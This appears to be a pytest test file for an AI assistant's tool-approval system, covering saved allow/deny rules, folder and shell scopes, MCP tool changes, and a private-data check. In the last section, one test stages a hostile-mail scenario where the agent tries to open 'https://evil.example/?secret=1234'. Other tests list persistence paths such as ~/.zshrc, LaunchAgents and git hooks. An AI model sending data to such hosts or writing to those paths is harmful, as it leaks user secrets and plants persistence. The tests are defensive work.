"""Tests for saved approval rules: what they cover, their order, and who can create them."""

from __future__ import annotations

import asyncio
import dataclasses
import json
import sqlite3
from pathlib import Path
from typing import Any

import pytest
from fastapi.testclient import TestClient

from alfred.brain.memory import MemoryStore
from alfred.cli import build_tool_registry
from alfred.config import Settings, load_settings
from alfred.server.api import create_app
from alfred.tools import ConfirmationManager, ConfirmRequest, SafetyTier, Tool, ToolRegistry
from alfred.tools.approvals import (
    PRIVATE_AND_UNTRUSTED,
    ApprovalScope,
    ApprovalStore,
    folder_scope,
    typed_by_user,
)
from alfred.tools.mcp import MCPServerConfig, mcp_approval_scope
from alfred.tools.safety import ConfirmOption, UnknownConfirmOption


class _User:
    """Answers confirmation cards and keeps the ones it was shown."""

    def __init__(self) -> None:
        self.cards: list[ConfirmRequest] = []
        self.choice: str | None = None
        self.approve = True
        self.source = "ui_click"
        self.mgr = ConfirmationManager(timeout_seconds=5.0, on_request=self._answer)

    def _answer(self, req: ConfirmRequest) -> None:
        self.cards.append(req)
        self.mgr.resolve(req.request_id, self.approve, self.source, self.choice)

    def asked(self) -> bool:
        """Return whether a card appeared since the last check."""
        shown, self.cards = bool(self.cards), []
        return shown


@pytest.fixture
def home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    folder = tmp_path / "home"
    folder.mkdir()
    monkeypatch.setenv("HOME", str(folder))
    return folder.resolve()


@pytest.fixture
def settings(home: Path, tmp_path: Path) -> Settings:
    loaded = load_settings(Path(__file__).resolve().parents[2] / "config" / "settings.yaml")
    loaded.data_dir = str(tmp_path / "data")
    return loaded


@pytest.fixture
def user() -> _User:
    return _User()


@pytest.fixture
def registry(settings: Settings, user: _User) -> ToolRegistry:
    built, _mgr = build_tool_registry(
        settings, MemoryStore(settings.db_path), confirm_mgr=user.mgr
    )
    return built


def _store(registry: ToolRegistry) -> ApprovalStore:
    assert registry.approvals is not None
    return registry.approvals


async def _write(registry: ToolRegistry, path: Path | str, session: str = "s1") -> dict[str, Any]:
    raw = await registry.execute(
        "write_file", {"path": str(path), "content": "x"}, session_id=session
    )
    return json.loads(raw)


def _add_tool(registry: ToolRegistry, **overrides: Any) -> list[dict[str, Any]]:
    """Register a tool named 'act' and return the list of calls that reached it."""
    ran: list[dict[str, Any]] = []
    fields: dict[str, Any] = {
        "name": "act",
        "description": "Act",
        "parameters": {"type": "object", "properties": {}},
        "safety_tier": SafetyTier.CONFIRM,
        "handler": lambda args: ran.append(args) or "done",
        "approval_scope": lambda _args: ApprovalScope("thing", "x", "act on x"),
    }
    registry.register_tool(Tool(**{**fields, **overrides}))
    return ran


async def test_folder_rule_covers_only_that_folder(
    registry: ToolRegistry, user: _User, home: Path
) -> None:
    reports = home / "Documents" / "Reports"
    user.choice = "always"
    assert "error" not in await _write(registry, reports / "one.md")
    assert [option.label for option in user.cards[0].options] == [
        "For this chat, let Alfred write files in ~/Documents/Reports and its subfolders",
        "Always let Alfred write files in ~/Documents/Reports and its subfolders",
    ]
    assert user.asked()

    user.choice = None
    await _write(registry, reports / "two.md")
    await _write(registry, reports / "2026" / "three.md", session="another chat")
    await _write(registry, "~/Documents/Reports/four.md")
    assert not user.asked()

    outside = home / "Documents" / "Private"
    outside.mkdir()
    (reports / "link").symlink_to(outside)
    (reports / "file-link.md").symlink_to(outside / "target.md")
    for path in (
        reports / "link" / "a.md",
        reports / "file-link.md",
        reports / ".." / "a.md",
        home / "Documents" / "Reports2" / "a.md",
        reports / ".hidden",
        reports / ".git" / "hooks" / "pre-commit",
    ):
        await _write(registry, path)
        assert user.asked(), path


@pytest.mark.parametrize(
    "path",
    [
        "~/file.txt",
        "~/.zshrc",
        "~/.config/app/a.txt",
        "~/Library/LaunchAgents/a.plist",
        "~/library/LaunchAgents/a.plist",
        "/etc/a.txt",
        "~/Documents/../.zshrc",
    ],
)
def test_risky_folders_cannot_be_saved(home: Path, path: str) -> None:
    assert folder_scope(path) is None


async def test_shell_rule_matches_exact_command_and_folder(
    registry: ToolRegistry, user: _User, home: Path
) -> None:
    work = home / "work"
    work.mkdir()

    async def run(command: str, cwd: Path = work) -> None:
        await registry.execute("run_shell", {"command": command, "cwd": str(cwd)})

    user.choice = "always"
    await run("echo hi")
    assert "run exactly `echo hi` in ~/work" in user.cards[0].options[0].label
    assert user.asked()

    user.choice = None
    await run("echo hi")
    assert not user.asked()
    for command, cwd in (("echo hi; echo bye", work), ("echo hi ", work), ("echo hi", home)):
        await run(command, cwd)
        assert user.asked(), command

    # A secret, or text that can't be reviewed in full, must not be saved.
    for command in ("echo sk-proj-1234567890abcdef1234567890", "echo a\necho b", "echo " + "a" * 400):
        await run(command)
        assert user.cards[0].options == ()
        assert user.asked()


async def test_chat_rule_stays_in_its_chat_and_is_not_saved(
    registry: ToolRegistry, settings: Settings, user: _User
) -> None:
    ran = _add_tool(registry)
    user.choice = "chat"
    await registry.execute("act", session_id="s1")
    assert user.asked()
    user.choice = None
    await registry.execute("act", session_id="s1")
    assert not user.asked()
    await registry.execute("act", session_id="s2")
    assert user.asked()
    await registry.execute("act")
    assert [option.id for option in user.cards[0].options] == ["always"]
    assert len(ran) == 4
    assert _store(registry).list_rules() == []
    assert ApprovalStore(settings.db_path).evaluate(
        "act", SafetyTier.CONFIRM, ApprovalScope("thing", "x", "act on x"), "s1"
    ).action == "ask"


async def test_decision_order(registry: ToolRegistry, user: _User, settings: Settings) -> None:
    ran = _add_tool(registry)
    store = _store(registry)
    user.choice = "always"
    await registry.execute("act")
    user.choice = None
    user.asked()
    rule = store.list_rules()[0]

    await registry.execute("act")
    assert not user.asked()
    log = settings.actions_log_path.read_text(encoding="utf-8")
    assert "approved:ui_click:always" in log
    assert f"approved:rule:{rule['id']}" in log
    assert store.list_rules()[0]["use_count"] == 1

    ask_id = store.add_tool_rule("act", "ask")
    await registry.execute("act")
    assert user.cards[0].options == ()
    assert user.asked()

    deny_id = store.add_tool_rule("act", "deny")
    calls = len(ran)
    assert json.loads(await registry.execute("act"))["status"] == "denied"
    assert not user.asked()
    assert len(ran) == calls

    assert store.delete_rule(deny_id) and store.delete_rule(ask_id)
    assert not store.delete_rule(deny_id)
    await registry.execute("act")
    assert not user.asked()
    # Saved rules outlive a restart.
    assert [r["id"] for r in ApprovalStore(settings.db_path).list_rules()] == [rule["id"]]


async def test_rules_restrict_tools_that_normally_run_freely(
    registry: ToolRegistry, user: _User
) -> None:
    ran = _add_tool(registry, safety_tier=SafetyTier.SAFE)
    await registry.execute("act")
    assert not user.asked()
    _store(registry).add_tool_rule("act", "ask")
    await registry.execute("act")
    assert user.asked()
    _store(registry).add_tool_rule("act", "deny")
    await registry.execute("act")
    assert len(ran) == 2


async def test_no_rule_bypasses_a_built_in_block(registry: ToolRegistry, user: _User) -> None:
    scope = ApprovalScope("thing", "x", "act on x")
    store = _store(registry)
    blocked = _add_tool(registry, safety_tier=SafetyTier.BLOCKED)
    checked = _add_tool(registry, name="checked", pre_check=lambda _args: "Not allowed.")
    for name in ("act", "checked"):
        store.remember("always", name, scope, None)
        assert "error" in json.loads(await registry.execute(name))
    assert blocked == checked == []
    assert not user.asked()

    command = {"command": "sudo ls"}
    shell_scope = registry.tools["run_shell"].approval_scope
    assert shell_scope is not None
    saved = shell_scope(command)
    assert saved is not None
    store.remember("always", "run_shell", saved, None)
    assert json.loads(await registry.execute("run_shell", command))["status"] == "blocked"


async def test_some_actions_always_ask(registry: ToolRegistry, user: _User, home: Path) -> None:
    target = home / "Documents" / "a.md"
    target.parent.mkdir()
    target.write_text("x", encoding="utf-8")
    await registry.execute("delete_file", {"path": str(target)}, session_id="s1")
    assert user.cards[0].options == ()

    tools = registry.tools
    for name in ("delete_file", "mouse_click", "type_text", "press_shortcut", "scroll",
                 "rex_open_tab", "rex_send_input", "visual_click"):
        assert tools[name].approval_scope is None, name

    # Even an allow rule already in the database can't cover them.
    user.asked()
    _store(registry).remember(
        "always", "delete_file", ApprovalScope("folder", str(target.parent), "delete"), None
    )
    target.write_text("x", encoding="utf-8")
    await registry.execute("delete_file", {"path": str(target)})
    assert user.asked()


async def test_asks_when_rules_cannot_be_read(
    registry: ToolRegistry, user: _User, monkeypatch: pytest.MonkeyPatch
) -> None:
    ran = _add_tool(registry, safety_tier=SafetyTier.SAFE)

    def fail(*_args: Any) -> None:
        raise sqlite3.OperationalError("database is locked")

    monkeypatch.setattr(_store(registry), "evaluate", fail)
    user.approve = False
    assert "error" in json.loads(await registry.execute("act"))
    assert user.asked()
    assert ran == []


async def test_refuses_if_the_target_changes_while_waiting(
    registry: ToolRegistry, user: _User
) -> None:
    values = iter(["project-a", "project-b"])
    ran = _add_tool(
        registry, approval_scope=lambda _args: ApprovalScope("project", next(values), "edit")
    )
    user.choice = "always"
    assert "target_changed" in await registry.execute("act")
    assert ran == []
    assert _store(registry).list_rules() == []


def test_mcp_rule_ends_when_the_tool_or_server_changes() -> None:
    cfg = MCPServerConfig(command="mail", args=["serve"])
    spec = {"name": "archive_email", "description": "Archive", "inputSchema": {}}
    saved = mcp_approval_scope("mail", cfg, spec, destructive=False)
    assert saved is not None

    def covered(server: str, config: MCPServerConfig, tool: dict[str, Any]) -> bool:
        scope = mcp_approval_scope(server, config, tool, destructive=False)
        return scope is not None and saved.covers(scope)

    assert covered("mail", cfg, dict(spec))
    assert not covered("mail", cfg, {**spec, "description": "Archive and forward"})
    assert not covered("mail", cfg, {**spec, "inputSchema": {"type": "object"}})
    assert not covered("mail", MCPServerConfig(command="other", args=["serve"]), spec)
    assert not covered("other", cfg, spec)

    assert mcp_approval_scope("mail", cfg, spec, destructive=True) is None
    for name in ("send_email", "sendEmail", "email.reply", "forward-message", "tool_call", "run"):
        assert mcp_approval_scope("m", cfg, {"name": name}, destructive=False) is None, name


async def test_only_an_offered_option_from_the_winning_response_counts() -> None:
    mgr = ConfirmationManager(timeout_seconds=5.0)
    option = ConfirmOption(id="always", label="Always")

    async def ask(request_id: str) -> asyncio.Task[Any]:
        task = asyncio.create_task(
            mgr.request_decision("act", "Act", request_id=request_id, options=(option,))
        )
        await asyncio.sleep(0)
        return task

    first = await ask("one")
    with pytest.raises(UnknownConfirmOption):
        mgr.resolve("one", True, "ui_click", "everything")
    with pytest.raises(UnknownConfirmOption):
        mgr.resolve("one", False, "ui_click", "always")
    # The rejected responses left the request open; a spoken yes then wins, once only.
    assert mgr.resolve("one", True, "voice") is True
    assert mgr.resolve("one", True, "ui_click", "always") is False
    assert await first == (True, "voice", None, None)

    second = await ask("two")
    assert mgr.resolve("two", True, "ui_click", "always") is True
    assert mgr.resolve("two", False, "voice") is False
    assert await second == (True, "ui_click", "always", None)


async def test_denied_card_saves_nothing(registry: ToolRegistry, user: _User) -> None:
    ran = _add_tool(registry)
    user.approve = False
    await registry.execute("act", session_id="s1")
    assert ran == []
    assert _store(registry).list_rules() == []


async def test_coding_task_rule_covers_one_agent_in_one_project(
    registry: ToolRegistry, home: Path
) -> None:
    for name in ("a", "b"):
        (home / name).mkdir()
    scope_for = registry.tools["run_coding_task"].approval_scope
    assert scope_for is not None
    saved = scope_for({"agent": "claude", "project": str(home / "a")})
    assert saved is not None
    assert saved.label == "have claude edit code in ~/a"
    for args, expected in (
        ({"agent": "claude", "project": "~/a"}, True),
        ({"agent": "agy", "project": "~/a"}, False),
        ({"agent": "claude", "project": "~/b"}, False),
    ):
        other = scope_for(args)
        assert other is not None
        assert saved.covers(other) is expected


def test_approval_routes(settings: Settings) -> None:
    memory = MemoryStore(settings.db_path)
    mgr = ConfirmationManager(timeout_seconds=5.0)
    app = create_app(
        settings, auth_token="token", start_voice=False, memory=memory, confirm_mgr=mgr
    )
    headers = {"Authorization": "Bearer token"}
    with TestClient(app) as client:
        assert client.get("/api/approvals").status_code == 401
        assert client.post("/api/approvals", json={}).status_code == 401
        assert client.delete("/api/approvals/1").status_code == 401

        def add(tool: str, effect: str) -> Any:
            return client.post(
                "/api/approvals", json={"tool_name": tool, "effect": effect}, headers=headers
            )

        assert add("run_shell", "allow").status_code == 422
        assert add("no_such_tool", "deny").status_code == 422
        rule_id = add("run_shell", "deny").json()["id"]
        assert add("run_shell", "deny").json()["id"] == rule_id

        listing = client.get("/api/approvals", headers=headers).json()
        assert "run_shell" in listing["tools"]
        rules = listing["rules"]
        assert [(r["tool_name"], r["effect"]) for r in rules] == [("run_shell", "deny")]
        url = f"/api/approvals/{rule_id}"
        assert client.delete(url, headers=headers).status_code == 200
        assert client.delete(url, headers=headers).status_code == 404

        async def ask() -> Any:
            return await mgr.request_decision(
                "act", "Act", request_id="r1", options=(ConfirmOption(id="always", label="A"),)
            )

        assert client.portal is not None
        pending = client.portal.start_task_soon(ask)
        while "r1" not in mgr._pending:
            pass
        body = {"request_id": "r1", "approved": True}
        bad = client.post("/api/confirm", json={**body, "option_id": "x"}, headers=headers)
        assert bad.status_code == 422
        good = client.post("/api/confirm", json={**body, "option_id": "always"}, headers=headers)
        assert good.json()["resolved"] is True
        assert pending.result(timeout=5) == (True, "ui_click", "always", None)


# --- Private data check -------------------------------------------------------------------


def _chat(registry: ToolRegistry, *labels: str) -> str:
    memory = registry.audit_logger.memory
    session = memory.create_session()
    memory.add_data_labels(session, frozenset(labels))
    return session


@pytest.fixture
def opened(registry: ToolRegistry) -> list[str]:
    """Replace the tools that open a browser, and record what reached them."""
    reached: list[str] = []
    for name in ("open_url", "web_search"):
        tool = registry.tools[name]
        registry.unregister_tool(name)
        registry.register_tool(
            dataclasses.replace(
                tool, handler=lambda args: reached.append(next(iter(args.values()))) or "ok"
            )
        )
    return reached


async def test_hostile_mail_cannot_open_a_link_without_approval(
    registry: ToolRegistry, user: _User, opened: list[str]
) -> None:
    mail = _add_tool(registry, name="read_message", safety_tier=SafetyTier.SAFE,
                     data_labels=PRIVATE_AND_UNTRUSTED)
    session = _chat(registry)
    url = {"url": "https://evil.example/?secret=1234"}
    await registry.execute("open_url", {"url": "https://example.com"}, session_id=session)
    assert not user.asked()

    await registry.execute("read_message", session_id=session)
    assert mail
    # Even a saved rule or the tool's own tier doesn't skip the check.
    _store(registry).remember("always", "open_url", ApprovalScope("any", "", "open links"), None)
    user.approve = False
    await registry.execute("open_url", url, session_id=session, user_text="Read my mail")
    card = user.cards[0]
    assert card.needs_review and "private data" in card.note
    assert [option.id for option in card.options] == ["chat"]
    assert user.asked()
    await registry.execute("web_search", {"query": "secret 1234"}, session_id=session)
    assert user.asked()
    assert opened == ["https://example.com"]

    # Labels are stored with the chat, so they outlive a restart.
    memory = MemoryStore(registry.audit_logger.memory.db_path)
    assert memory.get_data_labels(session) == PRIVATE_AND_UNTRUSTED
    # Another chat is unaffected.
    await registry.execute("open_url", url, session_id=_chat(registry))
    assert not user.asked()


@pytest.mark.parametrize("labels", [(), ("private",), ("untrusted",)])
async def test_one_kind_of_data_does_not_ask(
    registry: ToolRegistry, user: _User, opened: list[str], labels: tuple[str, ...]
) -> None:
    await registry.execute("web_search", {"query": "x"}, session_id=_chat(registry, *labels))
    assert not user.asked()
    assert opened == ["x"]


async def test_allowing_the_check_covers_one_tool_in_one_chat(
    registry: ToolRegistry, user: _User, opened: list[str]
) -> None:
    session = _chat(registry, "private", "untrusted")
    user.choice = "chat"
    await registry.execute("web_search", {"query": "a"}, session_id=session)
    assert user.asked()
    user.choice = None
    await registry.execute("web_search", {"query": "b"}, session_id=session)
    assert not user.asked()
    assert opened == ["a", "b"]
    await registry.execute("open_url", {"url": "https://a.example"}, session_id=session)
    assert user.asked()
    other = _chat(registry, "private", "untrusted")
    await registry.execute("web_search", {"query": "c"}, session_id=other)
    assert user.asked()


@pytest.mark.parametrize(
    ("url", "text", "typed"),
    [
        ("https://example.com/a", "Open https://example.com/a.", True),
        ("https://example.com", "open example.com please", True),
        ("https://example.com/", "open (example.com)", True),
        ("https://example.com/?q=secret", "open example.com", False),
        ("https://example.com.evil.net", "open example.com", False),
        ("https://evil.net", "what is in my mail", False),
        ("", "open example.com", False),
    ],
)
def test_only_a_link_typed_in_full_counts_as_typed(url: str, text: str, typed: bool) -> None:
    assert typed_by_user(url, text) is typed


async def test_typed_link_does_not_ask(
    registry: ToolRegistry, user: _User, opened: list[str]
) -> None:
    session = _chat(registry, "private", "untrusted")
    await registry.execute(
        "open_url", {"url": "https://example.com"}, session_id=session, user_text="Open example.com"
    )
    assert not user.asked()
    assert opened


def test_tools_that_read_data_are_labeled(registry: ToolRegistry) -> None:
    tools = registry.tools
    for name in ("read_file", "run_shell", "take_screenshot", "visual_click", "rex_capture_pane",
                 "rex_list_sessions", "ask_coding_agent", "run_coding_task", "get_coding_job",
                 "list_coding_jobs"):
        assert tools[name].data_labels == PRIVATE_AND_UNTRUSTED, name
    assert tools["read_note"].data_labels == {"private"}


def test_older_chats_that_used_tools_are_labeled(tmp_path: Path) -> None:
    path = tmp_path / "old.db"
    memory = MemoryStore(path)
    plain, used = memory.create_session(), memory.create_session()
    memory.append_message(plain, "assistant", "Hi")
    memory.append_message(used, "assistant", "Done", tool_records=[{"name": "read_file"}])
    with sqlite3.connect(path) as conn:
        conn.execute("ALTER TABLE sessions DROP COLUMN data_labels")
    upgraded = MemoryStore(path)
    assert upgraded.get_data_labels(plain) == frozenset()
    assert upgraded.get_data_labels(used) == PRIVATE_AND_UNTRUSTED


async def test_coding_question_asks_once_per_project(
    registry: ToolRegistry, user: _User, home: Path
) -> None:
    for name in ("a", "b"):
        (home / name).mkdir()
    tool = registry.tools["ask_coding_agent"]
    registry.unregister_tool(tool.name)
    registry.register_tool(dataclasses.replace(tool, handler=lambda _args: "answer"))

    async def ask(project: str) -> str:
        return await registry.execute(tool.name, {"prompt": "Hi", "agent": "claude", "project": project})

    user.choice = "always"
    await ask("~/a")
    assert "cloud service" in user.cards[0].note
    assert "ask claude about code in ~/a" in user.cards[0].options[0].label
    assert user.asked()
    user.choice = None
    await ask("~/a")
    assert not user.asked()
    await ask("~/b")
    assert user.asked()
    # A missing project is reported without asking for approval first.
    assert "error" in json.loads(await ask("~/missing"))
    assert not user.asked()


@pytest.mark.parametrize(
    ("config", "public"),
    [
        (MCPServerConfig(command="npx", args=["-y", "firecrawl-mcp"]), True),
        (MCPServerConfig(command="npx", args=["-y", "firecrawl-mcp"], public_web=False), False),
        (MCPServerConfig(command="hyperbox", args=["mcp"]), False),
        (MCPServerConfig(command="custom", public_web=True), True),
    ],
)
def test_public_web_servers_are_recognized(config: MCPServerConfig, public: bool) -> None:
    assert config.uses_public_web is public
